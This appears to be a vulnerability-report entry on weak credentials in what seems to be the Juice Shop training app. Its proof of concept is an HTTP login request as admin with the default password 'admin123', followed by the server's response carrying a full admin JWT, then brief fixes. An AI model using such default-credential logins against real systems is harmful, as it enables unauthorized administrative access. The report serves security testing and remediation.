**name**
Use of Weak Credentials
**risks**
exposed admin panel
**critScore**
10
**description**
The product uses weak credentials (such as a default key or hard-coded password) that can be calculated, derived, reused, or guessed by an attacker.
**poc**
```request
POST /rest/user/login HTTP/1.1
Host: shop.com
Content-Type: application/json
Cookie: language=en; welcomebanner_status=dismiss
Connection: keep-alive

{"email":"admin@juice-sh.op","password":"admin123"}
```

```response
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Feature-Policy: payment 'self'
X-Recruiting: /#/jobs
Content-Type: application/json; charset=utf-8
Content-Length: 799
ETag: W/"31f-RlVsJaLf+dMAEyWcW3AZNdncgf8"
Vary: Accept-Encoding
Date: Mon, 11 Aug 2025 12:12:01 GMT
Connection: keep-alive
Keep-Alive: timeout=5

{"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiJ9.eyJzdGF0dXMiOiJzdWNjZXNzIiwiZGF0YSI6eyJpZCI6MSwidXNlcm5hbWUiOiIiLCJlbWFpbCI6ImFkbWluQGp1aWNlLXNoLm9wIiwicGFzc3dvcmQiOiIwMTkyMDIzYTdiYmQ3MzI1MDUxNmYwNjlkZjE4YjUwMCIsInJvbGUiOiJhZG1pbiIsImRlbHV4ZVRva2VuIjoiIiwibGFzdExvZ2luSXAiOiIiLCJwcm9maWxlSW1hZ2UiOiJhc3NldHMvcHVibGljL2ltYWdlcy91cGxvYWRzL2RlZmF1bHRBZG1pbi5wbmciLCJ0b3RwU2VjcmV0IjoiIiwiaXNBY3RpdmUiOnRydWUsImNyZWF0ZWRBdCI6IjIwMjUtMDgtMTEgMTI6MDc6MjkuOTczICswMDowMCIsInVwZGF0ZWRBdCI6IjIwMjUtMDgtMTEgMTI6MDc6MjkuOTczICswMDowMCIsImRlbGV0ZWRBdCI6bnVsbH0sImlhdCI6MTc1NDkxNDMyMn0.JMhQSfwGuFs7OnEaw1G6uRjF4wvZr6ipxddBcBSOYDT5cOdz39ktG9vhKXqr1bpO8Q2XeyohU0bmYQBWP1Kgt3bWdlOwqQzF5ggbc1UxVQBOMinHLvav-oiLY-657zbc-0vCCjN30Lz6QPW_25qJXedVChsuWWD3Po9-Aj8uNwY","bid":1,"umail":"admin@juice-sh.op"}}
```
**urlPath**
http://shop.com/rest/user/login
**fix**
1. Password Policies
2. Rate Limit on login
3. MFA
